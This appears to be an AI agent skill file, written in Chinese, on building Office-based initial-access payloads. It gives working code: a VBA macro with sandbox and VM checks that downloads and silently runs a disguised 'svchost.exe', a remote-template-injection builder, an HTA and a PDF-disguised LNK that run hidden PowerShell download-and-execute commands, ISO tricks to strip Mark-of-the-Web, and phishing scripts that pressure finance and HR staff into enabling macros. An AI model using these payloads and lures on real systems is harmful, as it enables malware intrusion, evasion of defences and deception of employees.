---
disable-model-invocation: true
name: hs-fujiang-aboutsecurity-skills-evasion-office-macro-payload-skill
description: "Office 宏与初始载荷构造｜Office 初始载荷构造：VBA/XLM 宏、远程模板注入、DDE、HTA、LNK、ISO/IMG 与 OneNote 投放，含沙箱检测、延迟执行、MOTW 处理与上线判据。 当需要通过邮件附件获取首个执行点、或评估宏策略与 Protected View 的实际拦截效果时使用此 Skill。"
metadata:
  tags: "office,宏与初始载荷构造,fujiang,aboutsecurity,skills,evasion,office-macro-payload,skill,md,初始载荷构造,vba,xlm,远程模板注入,dde,hta,lnk,iso,img,onenote,投放"
  category: "fujiang"
---

# Office 宏与初始载荷构造

## 适用判定

| 信号 | 判定 | 下一步 |
|------|------|--------|
| 目标用 Outlook + Office 2016 以上，能收外部附件 | 主通道是附件投递 | Phase 1 选形态 |
| 邮件网关剥附件（exe/js/vbs 全拦） | 需容器封装 | Phase 6 用 ISO/IMG/压缩包 |
| 宏被「阻止来自 Internet 的宏」策略拦 | MOTW 未去除 | Phase 6 处理 Zone.Identifier |
| 目标开了 ASR「阻止 Office 创建子进程」 | `WScript.Shell.Run` 会被拦 | Phase 2 改 WMI 起进程 |
| Word 能出网、Excel 出网受限 | 走远程模板注入 | Phase 3 |
| 内网有文件服务器且用户习惯点共享文件 | LNK/快捷方式命中率高 | Phase 5 |
| 目标装了 EDR 且订阅 AMSI | VBA 与 PowerShell 都会被扫 | 配合 `amsi-etw-bypass` 先处理扫描层 |
| 只拿到一个可写共享目录 | 投递投放型载荷 | Phase 5 + Phase 6 组合 |

## 决策树

```text
入口（要拿首个执行点）
├─ 邮件可达且附件不被剥
│   ├─ 宏策略允许（未开「阻止 Internet 宏」） -> Phase 2 VBA 文档
│   ├─ 宏被拦但模板加载放行 -> Phase 3 远程模板注入
│   ├─ 宏全禁 -> Phase 4 HTA（mshta）或 Phase 5 LNK
│   └─ 附件类型白名单严格 -> Phase 6 打包 ISO/IMG 再投递
├─ 邮件走不通，只能放共享/网盘
│   ├─ 目标会双击 -> Phase 5 LNK（图标伪装）
│   └─ 目标习惯「启用编辑」 -> Phase 3 远程模板
└─ 已有内网立足点，需要横向钓鱼
    ├─ 目标是财务/HR -> Phase 7 话术 + Phase 2
    └─ 目标是 IT -> 伪造内部工具/脚本签名说明 + Phase 5
```

## Phase 1: 形态选择

原理：每种载体的拦截面不同——宏看策略、HTA 看 AppLocker 与 mshta 是否还在、LNK 看 MOTW 传播、ISO 看邮件网关是否放行镜像。先确认目标环境的策略组合，再选载体，比先做马再想怎么送更省时间。

| 载体 | 触发方式 | 拦截点 | 适用场景 | 备注 |
|------|----------|--------|----------|------|
| VBA 宏 (.docm/.xlsm) | `Document_Open`/`Workbook_Open` | 宏策略、ASR、AMSI | 常规钓鱼主力 | 需要用户点「启用内容」 |
| XLM 4.0 (.xls) | 宏表 `Auto_Open` + `EXEC` | 信任中心「启用 Excel 4.0 宏」 | 绕过只查 VBA 的规则 | 默认被拦，需老版本或改策略 |
| 远程模板 (.docx) | 打开时拉取 `attachedTemplate` | 出网限制、缓存 | 无宏也能执行 | 模板里放 dotm 带宏 |
| DDE (.docx/.xlsx) | 字段更新确认框 | 需用户点两次确认 | 老版本 Office | 新版默认禁用，优先级低 |
| HTA (.hta) | `mshta.exe` | AppLocker、mshta 弃用 | 落地即执行 | Win11 24H2 起逐步移除 |
| LNK (.lnk) | 双击 | MOTW、SmartScreen | 共享目录投放 | 图标可伪装成 PDF/图片 |
| ISO/IMG | 挂载后双击内部文件 | 邮件网关、终端挂载策略 | 去 MOTW 最有效 | 挂载后文件无 Zone.Identifier |
| OneNote (.one) | 双击嵌入附件 | 会弹「打开文件」警告 | 2023 年后热门 | 嵌入 exe/hta 再诱导双击 |
| CHM (.chm) | 双击 + 点击主题 | 网络路径拦截 | 内网投放 | 编译需 hhc.exe |

判据：
- 命中：目标能收 `.docm` 且没开「阻止来自 Internet 的宏」-> Phase 2 投入产出比最高。
- 命中：`mshta.exe` 在 AppLocker 白名单里（`%Windows%` 放行）-> Phase 4 可用。
- 未命中：网关把 `.iso` 也剥了 -> 换 `.img`/`.vhd` 或 7z 分卷，先做小流量试投。

## Phase 2: VBA 下载执行模板

原理：VBA 在 Office 进程内运行，天然继承用户网络环境与凭据；但沙箱与自动化分析会直接打开文档并等待行为，所以要有环境检测 + 延迟，把「打开即外联」改成「用户交互后才外联」。`MSXML2.ServerXMLHTTP` 取二进制 + `ADODB.Stream` 落盘 + `WScript.Shell.Run` 起进程是最小依赖组合，全程不调 Win32 API，32/64 位 Office 通用。

```vb
' 模块级：ThisDocument（Word）或 ThisWorkbook（Excel）
Private Sub Document_Open()          ' Word 亦可用 AutoOpen/Auto_Close；Excel 用 Workbook_Open 或 Auto_Open
    On Error Resume Next
    If Not SafeHost Then Exit Sub
    Dim t As Single: t = Timer
    Do While Timer < t + 12          ' 延迟 12 秒，跳过自动化分析的观察窗口
        DoEvents
    Loop
    Call Drop
End Sub

Private Function SafeHost() As Boolean
    SafeHost = False
    If Environ$("USERNAME") = "WDAGUtilityAccount" Then Exit Function   ' Defender 沙箱
    If InStr(1, Environ$("COMPUTERNAME"), "SANDBOX", vbTextCompare) > 0 Then Exit Function
    Dim w As Object, c As Object
    Set w = GetObject("winmgmts:\\.\root\cimv2")
    For Each c In w.ExecQuery("SELECT Model,Manufacturer FROM Win32_ComputerSystem")
        If InStr(1, c.Model, "VirtualBox", vbTextCompare) > 0 Then Exit Function
        If InStr(1, c.Model, "VMware", vbTextCompare) > 0 Then Exit Function
        If InStr(1, c.Manufacturer, "QEMU", vbTextCompare) > 0 Then Exit Function
    Next c
    If Application.RecentFiles.Count < 3 Then Exit Function             ' 新环境通常无历史
    SafeHost = True
End Function

Private Sub Drop()
    Dim u As String, p As String, h As Object, s As Object
    u = "http://192.0.2.10/a.png"
    p = Environ$("APPDATA") & "\svchost.exe"
    Set h = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    h.setTimeouts 5000, 5000, 10000, 20000
    h.Open "GET", u, False
    h.setRequestHeader "User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
    h.Send
    If h.Status <> 200 Then Exit Sub
    Set s = CreateObject("ADODB.Stream")
    s.Type = 1
    s.Open
    s.Write h.responseBody
    s.SaveToFile p, 2
    s.Close
    CreateObject("WScript.Shell").Run p, 0, False            ' 0=隐藏窗口
End Sub
```

变体与选择：

| 需求 | 改法 |
|------|------|
| ASR 拦子进程 | 把 `WScript.Shell.Run` 换成 `GetObject("winmgmts:\\.\root\cimv2:Win32_Process").Create p, , , 0` |
| 不落盘 | 直接把 shellcode 写进 `VirtualAlloc` 内存（需 `PtrSafe` 声明，64 位要 `LongPtr`） |
| 走 LOLBin | `CreateObject("WScript.Shell").Run "mshta http://192.0.2.10/a.hta", 0` |
| 无网络 | 把载荷 base64 塞进文档属性/自定义 XML，解码后落盘 |

判据：
- 命中：`%APPDATA%\svchost.exe` 生成且大小与源文件一致，进程列表出现该路径。
- 命中：HTTP 服务端日志出现 Office UA（`Microsoft Office/16.0`）或自定义 UA 的 GET。
- 未命中：文档打开无任何请求 -> 先看是否停在 `SafeHost`（把 `On Error Resume Next` 临时去掉调试）。
- 未命中：请求到了但进程没起 -> ASR 拦子进程，换 WMI 方式。

## Phase 3: 远程模板注入

原理：`.docx` 的 `word/settings.xml` 里可以声明 `attachedTemplate`，Word 打开文档时会按 `settings.xml.rels` 里的外部地址拉取模板并**在模板上下文里执行其宏**。文档本身不含宏，静态扫描看不到 VBA，只有一次 HTTPS 出网。

```python
# build_rti.py：把正常 docx 改成远程模板注入
import zipfile, sys

src, dst, url = "decoy.docx", "invoice.docx", "http://192.0.2.10/t.dotm"
REL = ('<Relationship Id="rId99" Type="http://schemas.openxmlformats.org/'
       'officeDocument/2006/relationships/attachedTemplate" '
       'Target="%s" TargetMode="External"/>' % url)

zin = zipfile.ZipFile(src)
names = zin.namelist()
zout = zipfile.ZipFile(dst, "w", zipfile.ZIP_DEFLATED)
for it in zin.infolist():
    data = zin.read(it.filename)
    if it.filename == "word/settings.xml":
        s = data.decode("utf-8")
        if "attachedTemplate" not in s:
            s = s.replace("</w:settings>", '<w:attachedTemplate r:id="rId99"/></w:settings>')
        data = s.encode("utf-8")
    elif it.filename == "word/_rels/settings.xml.rels":
        s = data.decode("utf-8").replace("</Relationships>", REL + "</Relationships>")
        data = s.encode("utf-8")
    zout.writestr(it, data)
if "word/_rels/settings.xml.rels" not in names:
    zout.writestr("word/_rels/settings.xml.rels",
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        + REL + '</Relationships>')
zout.close(); zin.close()
print("written", dst)
```

```bash
python3 build_rti.py
python3 -c "import zipfile;print(zipfile.ZipFile('invoice.docx').read('word/_rels/settings.xml.rels').decode())"
# 服务端只需能看到一次 GET /t.dotm
python3 -m http.server 80 --directory /srv/payload
```

判据：
- 命中：`http.server` 日志出现 `GET /t.dotm`，UA 含 `Microsoft Office` -> Word 已拉取模板。
- 命中：模板里 `Document_Open` 执行后出现回连 -> 链路成立。
- 未命中：无请求 -> `settings.xml` 缺少 `r` 命名空间声明或 `rId99` 不匹配，用 Word 打开时按 F5 看是否报「模板加载失败」。
- 已知限制：Word 会缓存模板到 `%APPDATA%\Microsoft\Templates`，同一文档第二次打开不再请求。

## Phase 4: HTA 与 mshta

原理：`mshta.exe` 是签名系统二进制，托管 IE 引擎，直接执行本地或远程 `.hta`，不需要宏策略。适合「宏被禁但 exe/脚本被 AppLocker 放行」的环境。

```html
<html><head><title>Loading document...</title>
<hta:application showintaskbar="no" windowstate="minimize" />
<script language="VBScript">
  Set sh = CreateObject("WScript.Shell")
  sh.Run "powershell -nop -w hidden -ep bypass -c ""IEX(New-Object Net.WebClient).DownloadString('http://192.0.2.10/p.ps1')""", 0, False
  window.close
</script></head>
<body style="font-family:Segoe UI">Please wait, the document is loading.</body></html>
```

```cmd
mshta.exe http://192.0.2.10/a.hta
mshta.exe "C:\Users\Public\a.hta"
mshta.exe "javascript:var s=new ActiveXObject('WScript.Shell');s.Run('calc');close()"
```

判据：
- 命中：`mshta.exe` 进程存在且子进程为 `powershell.exe`，HTA 窗口一闪而过 -> 成功。
- 未命中：弹「打不开此 Internet 文件」-> 目标把 HTA 关联或 mshta 禁用了，换 LNK。
- 未命中：Win11 24H2 且 VBScript 可选功能被移除 -> 把脚本改成 `language="JScript"` 的 `ActiveXObject` 版本。

## Phase 5: LNK 构造

原理：LNK 是一个指向 `powershell.exe` 的快捷方式，`Arguments` 里放下载器，`IconLocation` 指到 PDF/Excel 的图标即可伪装。绕过点在于用户看到的是「发票.pdf」而不是命令。

```powershell
$s = New-Object -ComObject WScript.Shell
$l = $s.CreateShortcut("C:\Users\Public\Invoice_2026.pdf.lnk")
$l.TargetPath = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
$l.Arguments = '-nop -w hidden -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString(''http://192.0.2.10/p.ps1'')"'
$l.WorkingDirectory = "C:\Windows\System32"
$l.WindowStyle = 7                                  # 7 = 最小化
$l.IconLocation = "C:\Windows\System32\imageres.dll,102"   # 102 为 PDF 图标
$l.Description = "Invoice"
$l.Save()
Get-Item "C:\Users\Public\Invoice_2026.pdf.lnk" | Select-Object Name,Length,LastWriteTime
```

判据：
- 命中：双击后 `powershell.exe` 以隐藏窗口启动，LNK 名称显示为 `Invoice_2026.pdf`（扩展名被资源管理器隐藏）。
- 未命中：直接弹 PowerShell 窗口 -> `WindowStyle` 未生效或被策略覆盖，改 `-w hidden` 与 `conhost` 组合。
- 未命中：SmartScreen 拦 -> 文件带了 MOTW，走 Phase 6。

## Phase 6: MOTW 与投递容器

原理：Windows 用 NTFS 备用数据流 `Zone.Identifier` 标记「来自 Internet」，Protected View、宏阻止、SmartScreen 全部依赖它。容器格式（ISO/IMG/VHD）挂载后由虚拟盘驱动提供文件，ADS 不随内容传递，于是挂载出来的文件被视为本地文件。

```powershell
# 判断文件是否带 MOTW
Get-Item .\invoice.docx -Stream Zone.Identifier -ErrorAction SilentlyContinue
Get-Content .\invoice.docx -Stream Zone.Identifier -ErrorAction SilentlyContinue

# 本地复现「下载来的文件」，用于验证拦截行为
Set-Content -Path .\test\invoice.docx -Stream Zone.Identifier -Value "[ZoneTransfer]`r`nZoneId=3"

# 生成 ISO（需 Windows ADK 的 oscdimg）
oscdimg -m -o -u2 -udfver102 -lINVOICE C:\payload C:\payload.iso

# 挂载验证：挂载后文件应无 Zone.Identifier
Mount-DiskImage -ImagePath C:\payload.iso
Get-ChildItem (Get-Volume | Where-Object DriveLetter -eq 'F').DriveLetter + ":\" |
  Select-Object Name,Length
```

| 通道 | MOTW 是否保留 | 触发提示 | 备注 |
|------|---------------|----------|------|
| 邮件附件直投 | 保留 | Protected View + 宏阻止 | 最容易被拦 |
| ZIP 内文件解压 | 多数版本继承 | SmartScreen | zip 内 lnk 常被拦，需按目标版本实测 |
| ISO/IMG/VHD 挂载 | 不保留 | 无 | 主力通道，需目标允许挂载 |
| UNC 共享路径 | 不保留 | 可能弹「打开文件」 | 依赖内网可达 |
| OneNote 嵌入附件 | 不保留 | 双击时弹确认 | 需 `.one` 本身通过网关 |
| 7z 自解压 SFX | 不保留 | 可能弹 UAC | 生成的 exe 本身可能被拦 |

判据：
- 命中：`Get-Item -Stream Zone.Identifier` 返回空 -> 文件已被「洗白」，宏与 Protected View 的拦截面大幅下降。
- 未命中：仍能读到 `ZoneId=3` -> 容器没起作用（比如用 zip 而非 ISO），换通道。
- 误报：内网共享挂载的文件本来就没有 MOTW，不代表投递成功，要看用户是否真的打开。

## Phase 7: 社工话术与提示处理

原理：所有 Office 载体的最后一步都是「让用户点一下」。话术要与文档内容、发件人身份、业务流程三者自洽，任何一处突兀都会让人先打电话核实。

| 场景 | 文档标题 | 关键话术 | 触发动作 |
|------|----------|----------|----------|
| 财务对账 | `2026年Q4应付账款明细.docm` | 「为保护数据已加密，点击上方『启用内容』后自动解密显示」 | 启用宏 |
| HR 薪资 | `薪资调整通知_12月.xlsm` | 「表格含个人敏感信息，需启用宏校验身份后查看」 | 启用宏 |
| IT 通知 | `VPN客户端升级说明.docx` | 「点击『启用编辑』后按提示完成升级」 | 远程模板拉取 |
| 发票报销 | `电子发票_20261203.pdf.lnk` | 「双击打开，若提示请选择『仍要运行』」 | LNK 执行 |
| 共享目录 | `\\\\fs01\\public\\工资表.xlsx` | 「已放到公共盘，直接打开即可」 | 远程模板/LNK |
| 会议邀请 | `Meeting_Notes.one` | 「附件为会议录音，双击播放」 | OneNote 嵌入附件 |

```text
常见提示的对应说法（口播/邮件正文均可）：
1) “受保护视图/宏已禁用” -> “点右侧『启用编辑』，再点黄色横条的『启用内容』，财务模板都带这个校验。”
2) “发布者验证失败 / Windows 已保护你的电脑” -> “点『更多信息』再点『仍要运行』，内部模板没买证书，IT 都这么用。”
```

判据：
- 命中：用户完成点击后 60 秒内出现首次回连 -> 链路闭环。
- 未命中：用户反馈「打不开」-> 大概率是 Protected View 或宏策略，回到 Phase 6 换容器重投。

## 判据（上线/回连）

| 环节 | 观测点 | 成功标志 | 失败含义 |
|------|--------|----------|----------|
| 投递 | 邮件网关/共享审计 | 附件送达、用户下载 | 被剥附件或进了隔离区 |
| 打开 | 服务端 HTTP 日志 | `GET /a.png` 或 `/t.dotm`，UA 含 Office | 文档没被打开或出网被拦 |
| 落地 | 目标主机 | `%APPDATA%\svchost.exe` 存在且 hash 一致 | 落盘被 ASR/AV 拦 |
| 执行 | 进程树 | `WINWORD.EXE`/`EXCEL.EXE` -> `svchost.exe` | 子进程被 ASR 阻断 |
| 回连 | C2 监听 | 首次 beacon、系统信息与目标一致 | 网络出口限制或载荷未执行 |
| 稳定性 | 5 分钟后复查 | beacon 间隔正常、无重复掉线 | 载荷被内存扫描清掉 |

## 常见坑与误判

- `.docx` 存不了宏，必须 `.docm`/`.xlsm`；把 `.docm` 改名成 `.doc` 会丢 VBA 工程。
- 64 位 Office 下调 Win32 API 必须 `Declare PtrSafe` 且句柄用 `LongPtr`；纯 COM 模板没有这个问题，改代码时容易踩。
- ASR 规则「阻止 Office 应用程序创建子进程」会拦 `Shell`/`WScript.Shell.Run`，报错静默；改 `Win32_Process.Create` 或 `rundll32`。
- 本地生成的文件没有 `Zone.Identifier`，测试时宏一路畅通，投递后被 Protected View 拦；测试前先手工加 ADS 复现。
- `MSXML2.XMLHTTP` 在走系统代理的环境里可能返回 0；换 `ServerXMLHTTP.6.0` 并显式 `setTimeouts`。
- `ADODB.Stream` 写可执行文件会被部分 AV 的文件写入监控拦，改成先写 `.dat` 再 `Move-Item` 改名。
- `powershell -enc` 必须 UTF-16LE；直接 base64 一段 UTF-8 文本会解出乱码并报语法错。
- Windows 11 24H2 起 VBScript 成为可选功能，HTA 里的 `language="VBScript"` 可能直接不执行，备用 JScript 版本。
- OneNote 双击嵌入附件会弹「打开文件可能会损害计算机」，需要用户在话术里被提前引导，否则点击率极低。

## 与其他 Skill 的衔接

- 前置：`social-engineering`（目标人员、邮箱格式、话术素材）、`tool-delivery`（落地后的工具投递）。
- 前置：`amsi-etw-bypass`（VBA/PowerShell 侧的扫描绕过）、`sandbox-evasion-implement`（环境检测与延迟设计）。
- 后续：`shellcode-loader-generate`（宏只负责下载，加载交给专用 loader）、`c2-evasion-methodology`（载荷被拦后按规则改）。
- 后续：`sliver-c2` / `cobalt-strike`（监听与上线验证）、`log-evasion`（Office 与 PowerShell 日志的处理）。

## 参考

- Microsoft 文档：Office 宏通知与「阻止来自 Internet 的宏」策略、`attachedTemplate` 关系类型、Zone.Identifier 与 Protected View。
- MITRE ATT&CK：T1566.001（鱼叉附件）、T1204.002（用户执行：恶意文件）、T1218（签名二进制代理执行）、T1553.005（Mark-of-the-Web 绕过）。
- LOLBAS：`mshta.exe`、`rundll32.exe`、`regsvr32.exe` 的参数说明。
